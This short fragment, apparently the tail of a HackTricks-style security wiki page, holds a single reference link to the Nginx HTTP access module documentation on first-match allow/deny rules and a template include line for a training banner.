- [27] [Nginx HTTP 访问模块：首个匹配的允许/拒绝规则](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
